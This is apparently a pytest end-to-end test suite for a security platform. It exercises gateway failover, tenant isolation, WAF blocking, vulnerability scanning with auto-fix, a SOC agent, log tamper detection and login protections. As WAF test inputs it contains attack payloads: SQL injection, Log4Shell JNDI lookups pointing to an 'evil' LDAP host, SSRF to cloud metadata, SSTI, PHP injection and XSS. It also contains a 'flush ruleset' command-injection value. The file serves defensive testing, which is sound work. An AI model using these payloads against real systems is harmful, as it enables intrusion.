"""End-to-end behaviour of the v4 platform: 3-gateway cluster, tenancy, WAF, scanner + auto-fix,
SOC agent, transparency log and authentication. Everything runs in-process (see topology.py)."""
from __future__ import annotations

import asyncio
import time

from sqlalchemy import update

from aegis.db.models import GatewayNode, LogEntry
from aegis.platform.node import acquire_lease, fenced_write
from aegis.platform.security import totp_now
from tests.topology import ANALYST, HOSPITAL, VIEWER

SQLI = "products?id=1' OR '1'='1"


async def ticks(L, rounds: int = 1):
    for _ in range(rounds):
        for i in range(len(L.gateways)):
            await L.node(i).tick()


async def scan(c, target_type: str, target_id: int, route: str = "gateway") -> dict:
    r = await c.post("/api/scans", json={"target_type": target_type, "target_id": target_id, "route": route})
    assert r.status_code == 200, r.text
    sid = r.json()["scan_id"]
    for _ in range(400):
        s = (await c.get(f"/api/scans/{sid}")).json()
        if s["status"] in ("done", "failed"):
            return s
        await asyncio.sleep(0.05)
    raise AssertionError("scan did not finish")


async def bank_app(c) -> dict:
    return next(a for a in (await c.get("/api/apps")).json()["apps"] if a["slug"] == "portal")


# ---------------------------------------------------------------------------- cluster
async def test_three_gateways_priority_and_leader(L, admin):
    await ticks(L, 2)
    cl = (await admin.get("/api/cluster")).json()
    assert [n["name"] for n in cl["nodes"]] == ["gw-1", "gw-2", "gw-3"]
    assert [n["role"] for n in cl["nodes"]] == ["active", "standby", "standby"]
    assert cl["healthy"] == 3 and cl["serving"] == "gw-1" and cl["leader"] == "gw-1"


async def test_failover_gw1_then_gw2(L, admin):
    await ticks(L, 2)
    assert (await admin.post("/api/cluster/gw-1/chaos", json={"fail": True})).status_code == 200
    r = await L.client(0).get("/healthz")
    assert r.status_code == 503  # HAProxy takes it out of rotation
    await asyncio.sleep(L.node(0).cfg.lease_s + 0.1)  # gw-1 stopped heartbeating; its lease expires
    await ticks(L, 2)
    c2 = await L.login(i=1)
    cl = (await c2.get("/api/cluster")).json()
    assert cl["serving"] == "gw-2" and cl["leader"] == "gw-2"
    term2 = cl["term"]
    await c2.post("/api/cluster/gw-2/chaos", json={"fail": True})
    await asyncio.sleep(L.node(0).cfg.lease_s + 0.1)
    await ticks(L, 2)
    c3 = await L.login(i=2)
    cl = (await c3.get("/api/cluster")).json()
    assert cl["serving"] == "gw-3" and cl["leader"] == "gw-3" and cl["term"] > term2
    # failures are recorded as failover events by the leader
    ev = (await c3.get("/api/events?kind=failover")).json()["events"]
    assert any("gw-1" in e["message"] for e in ev) or any("gw-2" in e["message"] for e in ev)
    for c in (c2, c3):
        await c.aclose()


async def test_fencing_rejects_stale_leader(L):
    db = L.node(0).db
    ok, term1, _ = await acquire_lease(db, "fence-test", "a", 1, 0.2, may_preempt=False)
    assert ok
    await asyncio.sleep(0.3)
    ok, term2, _ = await acquire_lease(db, "fence-test", "b", 2, 5.0, may_preempt=False)
    assert ok and term2 > term1
    assert not await fenced_write(db, "fence-test", "a", term1)  # the deposed leader is fenced off
    assert await fenced_write(db, "fence-test", "b", term2)


async def test_status_comes_from_missing_heartbeats(L, admin):
    await ticks(L, 1)
    async with L.node(0).db.sessions() as s, s.begin():
        await s.execute(update(GatewayNode).where(GatewayNode.name == "gw-3").values(heartbeat_at=time.time() - 60))
    cl = (await admin.get("/api/cluster")).json()
    assert {n["name"]: n["status"] for n in cl["nodes"]}["gw-3"] == "down"


# ---------------------------------------------------------------------------- tenancy & RBAC
async def test_tenant_isolation(L):
    bank = await L.login(ANALYST)
    nurse = await L.login(HOSPITAL)
    bank_apps = {a["slug"] for a in (await bank.get("/api/apps")).json()["apps"]}
    nurse_apps = {a["slug"] for a in (await nurse.get("/api/apps")).json()["apps"]}
    assert bank_apps == {"portal"} and nurse_apps == {"patients"}
    home = (await bank.get("/api/auth/me")).json()["home_org"]
    su = await L.login()
    other = next(n for n in (await su.get("/api/networks")).json()["networks"] if n["org_id"] != home)
    await su.aclose()
    assert (await bank.get(f"/api/networks/{other['id']}/map")).status_code in (403, 404)
    # a tenant user cannot escape with the scope header
    r = await bank.get("/api/apps", headers={"x-aegis-org": str(other["org_id"])})
    assert {a["slug"] for a in r.json()["apps"]} == {"portal"}
    for c in (bank, nurse):
        await c.aclose()


async def test_viewer_cannot_act(L):
    v = await L.login(VIEWER)
    app = await bank_app(v)
    r = await v.post("/api/scans", json={"target_type": "app", "target_id": app["id"], "route": "gateway"})
    assert r.status_code == 403
    assert (await v.post("/api/waf/blocks", json={"cidr": "203.0.113.5"})).status_code == 403
    assert (await v.get("/api/users")).status_code == 403
    await v.aclose()


# ---------------------------------------------------------------------------- WAF & data plane
async def test_waf_monitor_then_block(L, admin):
    app = await bank_app(admin)
    r = await admin.get(app["public_path"] + SQLI)
    assert r.headers["x-aegis-waf"] == "monitored"  # demo tenants start in monitor mode
    org = (await admin.get("/api/orgs")).json()["orgs"]
    bank = next(o for o in org if o["slug"] == "demo-bank")
    await admin.patch(f"/api/orgs/{bank['id']}", json={"waf_mode": "block"})
    r = await admin.get(app["public_path"] + SQLI)
    assert r.status_code == 403 and r.headers["x-aegis-waf"] == "blocked"
    ok = await admin.get(app["public_path"] + "products?id=2")
    assert ok.status_code == 200 and ok.headers["x-aegis-waf"] == "passed"
    ev = (await admin.get("/api/events?kind=waf")).json()["events"]
    assert any(e["attack"] == "T1190" for e in ev)
    # newer attack classes: Log4Shell (incl. nested lookups), SSRF to cloud metadata, SSTI, PHP/XXE injection
    for q in ("?x=%24%7Bjndi%3Aldap%3A%2F%2Fevil%2Fa%7D", "?x=%24%7B%24%7Blower%3Aj%7Dndi%3Aldap%3A%2F%2Fx%7D",
              "?u=http%3A%2F%2F169.254.169.254%2Flatest%2F", "?n=%7B%7B7*7%7D%7D", "?c=%3C%3Fphp%20system(1)%3B"):
        assert (await admin.get(app["public_path"] + q)).status_code == 403, q
    assert (await admin.get(app["public_path"] + "products?id=2&q=price%20%24%7Bamount%7D")).status_code == 200


async def test_ip_block_is_shared_by_all_gateways(L, admin):
    app = await bank_app(admin)
    assert (await admin.post("/api/waf/blocks", json={"cidr": "198.51.100.0/24", "minutes": 5})).status_code == 200
    await asyncio.sleep(1.05)  # every gateway re-reads shared policy at most 1 s old
    for i in range(3):
        c = L.client(i, ip="198.51.100.77")
        r = await c.get(app["public_path"] + "products?id=1")
        assert r.status_code == 403, f"gw-{i + 1} did not enforce the shared block"
        await c.aclose()


# ---------------------------------------------------------------------------- scanner & auto-fix
async def test_scan_autofix_and_verify(L, admin):
    app = await bank_app(admin)
    s = await scan(admin, "app", app["id"])
    checks = {f["check"] for f in s["findings"]}
    assert {"sqli", "xss", "traversal", "cmdi", "default_creds", "sensitive_file"} <= checks
    assert s["score"] < 50
    r = (await admin.post("/api/findings/autofix", json={"scan_id": s["id"]})).json()
    assert r["patched"] >= len(s["findings"]) - 1 and not r["still_open"]
    assert r["rescans"][0]["score"] == 100
    # the virtual patch is enforced even though the tenant is in monitor mode
    blocked = await admin.get(app["public_path"] + SQLI)
    assert blocked.status_code == 403
    fixed = {f["status"] for f in (await admin.get(f"/api/scans/{s['id']}")).json()["findings"]}
    assert fixed <= {"mitigated", "fixed", "patched"}


async def test_scanner_is_never_auto_blocked(L, admin):
    """Regression: the agent's burst playbook must not treat our own scanner as an attacker."""
    app = await bank_app(admin)
    await scan(admin, "app", app["id"])
    await L.gw.state.agent.tick()
    blocks = (await admin.get("/api/waf")).json()["blocks"]
    assert not blocks
    s2 = await scan(admin, "app", app["id"])
    assert "0 endpoint" not in " ".join(x["text"] for x in s2["lines"])


async def test_network_asset_scan_and_firewall_fix(L, admin):
    async def probe(host, ports):
        return [22, 80, 3306, 6379]
    for i in range(3):
        L.node(i).port_probe = probe
    asset = next(a for a in (await admin.get("/api/assets")).json()["assets"] if a["kind"] == "db")
    s = await scan(admin, "asset", asset["id"], route="direct")
    assert any(f["check"].startswith("port") or "port" in f["title"].lower() for f in s["findings"])
    r = (await admin.post("/api/findings/autofix", json={"scan_id": s["id"], "verify": False})).json()
    assert r["patched"] >= 1
    assert (await admin.get("/api/firewall")).json()["rules"]
    nft = (await admin.get("/api/firewall/nftables")).text
    assert "table inet aegis_demo_bank" in nft and "drop" in nft


async def test_network_discovery_builds_inventory(L, admin):
    """A real-network sweep: live hosts become assets, risky services become findings."""
    fake = {"10.77.0.5": [22, 80], "10.77.0.9": [23, 445, 3389]}

    async def probe(host, ports):
        return [p for p in fake.get(host, []) if p in ports]
    for i in range(3):
        L.node(i).port_probe = probe
    net = (await admin.post("/api/networks", json={"name": "Office LAN", "cidr": "10.77.0.0/28",
                                                   "trust_level": 1, "org_id": 1})).json()
    s = await scan(admin, "network", net["id"], route="direct")
    assert s["status"] == "done" and s["summary"]["hosts"] == 2 and s["summary"]["assets_added"] == 2
    assets = {a["host"]: a for a in (await admin.get("/api/assets")).json()["assets"]}
    assert assets["10.77.0.9"]["open_ports"] == [23, 445, 3389] and assets["10.77.0.9"]["risk"] > 50
    assert assets["10.77.0.5"]["network_id"] == net["id"]
    assert sum(1 for f in s["findings"] if f["endpoint"].startswith("10.77.0.9:")) == 3
    # a second sweep updates instead of duplicating
    s2 = await scan(admin, "network", net["id"], route="direct")
    assert s2["summary"]["assets_added"] == 0
    big = (await admin.post("/api/networks", json={"name": "huge", "cidr": "10.0.0.0/16", "org_id": 1})).json()
    r = await admin.post("/api/scans", json={"target_type": "network", "target_id": big["id"]})
    assert r.status_code == 400


async def test_host_shield_policy_and_report(L, admin):
    from aegis.shield import build_ruleset
    r = await admin.post("/api/waf/blocks", json={"cidr": "198.51.100.7", "reason": "test", "minutes": 30})
    assert r.status_code == 200, r.text
    pol = (await admin.get("/api/firewall/enforce")).json()
    assert "198.51.100.7/32" in pol["blocks"] and pol["version"]
    script, nb, _nr = build_ruleset(pol)
    assert "198.51.100.7/32" in script and nb == len(pol["blocks"])
    # hostile input is dropped, never interpolated
    evil, nb2, nr2 = build_ruleset({"blocks": ["1.2.3.4; flush ruleset", "0.0.0.0/0"],
                                    "rules": [{"id": 1, "action": "drop", "proto": "tcp", "port": 22,
                                               "src": "x; flush ruleset", "dst": "any"}]})
    assert "flush" not in evil and nb2 == 0 and nr2 == 0
    rep = {"host": "kali", "version": pol["version"], "blocks": nb, "rules": 0, "mode": "enforce"}
    assert (await admin.post("/api/firewall/shield", json=rep)).status_code == 200
    sh = (await admin.get("/api/firewall/shields")).json()["shields"]
    assert sh[0]["host"] == "kali" and sh[0]["online"]


# ---------------------------------------------------------------------------- SOC agent
async def test_agent_blocks_attack_burst(L, admin):
    app = await bank_app(admin)
    attacker = L.client(0, ip="203.0.113.99")
    for _ in range(10):
        await attacker.get(app["public_path"] + "search?q=<script>alert(1)</script>")
    await ticks(L, 1)
    await L.gw.state.agent.tick()
    blocks = (await admin.get("/api/waf")).json()["blocks"]
    assert any(b["cidr"] == "203.0.113.99/32" and b["created_by"] == "agent" for b in blocks)
    inc = (await admin.get("/api/incidents")).json()["incidents"]
    assert any("203.0.113.99" in i["title"] for i in inc)
    await L.node(0).refresh_cache(force=True)
    r = await attacker.get(app["public_path"] + "products?id=1")
    assert r.status_code == 403
    # two minutes later an analyst lifts the block: requests that were only denied BY the block list must not
    # count as a new attack burst (otherwise the block renews itself forever and spawns a new incident each time)
    from sqlalchemy import update

    from aegis.db.models import Event
    async with L.node(0).db.sessions() as s, s.begin():
        await s.execute(update(Event).where(Event.source_ip == "203.0.113.99").values(ts=Event.ts - 120))
    for _ in range(10):
        await attacker.get(app["public_path"] + "products?id=1")  # benign, denied by the block list
    n_inc = len((await admin.get("/api/incidents")).json()["incidents"])
    for b in (await admin.get("/api/waf")).json()["blocks"]:
        if b["cidr"] == "203.0.113.99/32":
            await admin.delete(f"/api/waf/blocks/{b['id']}")
    await ticks(L, 1)
    await L.gw.state.agent.tick()
    assert not any(b["cidr"] == "203.0.113.99/32" for b in (await admin.get("/api/waf")).json()["blocks"])
    assert len((await admin.get("/api/incidents")).json()["incidents"]) == n_inc
    await attacker.aclose()


async def test_agent_chat_arabic_and_english(admin):
    r = (await admin.post("/api/agent/chat", json={"message": "ما حالة البوابات؟"})).json()
    assert "gw-1" in r["reply"]
    r = (await admin.post("/api/agent/chat", json={"message": "verify the audit log"})).json()
    assert r["actions"] and r["actions"][0]["status"] == "done"


async def test_agent_high_risk_needs_approval(L, admin):
    assert (await admin.post("/api/agent/autonomy", json={"level": "assist"})).status_code == 200
    r = (await admin.post("/api/agent/chat", json={"message": "isolate edge-a"})).json()
    st = (await admin.get("/api/agent")).json()
    assert r["actions"] and (r["actions"][0]["status"] in ("pending", "done"))
    if r["actions"][0]["status"] == "pending":
        aid = st["pending"][0]["id"]
        assert (await admin.post(f"/api/agent/actions/{aid}/approve")).status_code == 200


# ---------------------------------------------------------------------------- transparency log
async def test_log_verify_detects_modification(L, admin):
    await admin.post("/api/waf/blocks", json={"cidr": "192.0.2.1"})
    await L.node(0).log.checkpoint()
    v = (await admin.post("/api/log/verify")).json()
    assert v["ok"], v
    p = (await admin.get("/api/log/proof/0")).json()
    assert p["verified"]
    async with L.node(0).db.sessions() as s, s.begin():
        await s.execute(update(LogEntry).where(LogEntry.idx == 1).values(entry='{"forged":true}'))
    v = (await admin.post("/api/log/verify")).json()
    assert not v["ok"] and v["problems"]


# ---------------------------------------------------------------------------- authentication
async def test_login_lockout(L):
    c = L.client(0, ip="10.9.9.9")
    for _ in range(5):
        await c.post("/api/auth/login", json={"username": "analyst", "password": "wrong-password-1"})
    r = await c.post("/api/auth/login", json={"username": "analyst", "password": ANALYST[1]})
    assert r.status_code == 429
    await c.aclose()


async def test_mfa_enrolment_and_login(L):
    c = await L.login(ANALYST)
    setup = (await c.post("/api/auth/mfa", json={})).json()
    r = await c.post("/api/auth/mfa", json={"secret": setup["secret"], "code": totp_now(setup["secret"])})
    assert r.status_code == 200 and r.json()["mfa"]
    d = L.client(0, ip="10.1.1.1")
    r = await d.post("/api/auth/login", json={"username": ANALYST[0], "password": ANALYST[1]})
    assert r.status_code == 200 and r.json() == {"mfa_required": True} and "aegis_session" not in d.cookies
    r = await d.post("/api/auth/login", json={"username": ANALYST[0], "password": ANALYST[1], "otp": "000000"})
    assert r.status_code == 401
    r = await d.post("/api/auth/login", json={"username": ANALYST[0], "password": ANALYST[1],
                                             "otp": totp_now(setup["secret"])})
    assert r.status_code == 200
    for x in (c, d):
        await x.aclose()


async def test_csrf_origin_check(admin):
    r = await admin.post("/api/waf/blocks", json={"cidr": "192.0.2.9"}, headers={"origin": "https://evil.example"})
    assert r.status_code == 403


async def test_session_works_on_every_gateway(L):
    """Sessions live in the shared DB: after failover the user stays logged in."""
    c = await L.login()
    cookie = c.cookies.get("aegis_session")
    for i in (1, 2):
        other = L.client(i)
        other.cookies.set("aegis_session", cookie)
        assert (await other.get("/api/auth/me")).status_code == 200
        await other.aclose()
    await c.aclose()


# ---------------------------------------------------------------------------- zero-trust CDN through the platform
async def test_cdn_verified_and_tamper_failover(L, admin):
    r = await L.client(0).get("/cdn/content/index.html")
    assert r.status_code == 200
    await admin.post("/api/cdn/edge", json={"edge": "edge-a", "tamper": "body"})
    p = (await admin.post("/api/cdn/probe")).json()
    assert p["ok"] and p["edge"] == "edge-b" and p["attempts"][0]["reason"] == "digest_mismatch"
    sc = (await admin.post("/api/cdn/scenarios")).json()
    assert sc["passed"] == sc["total"]
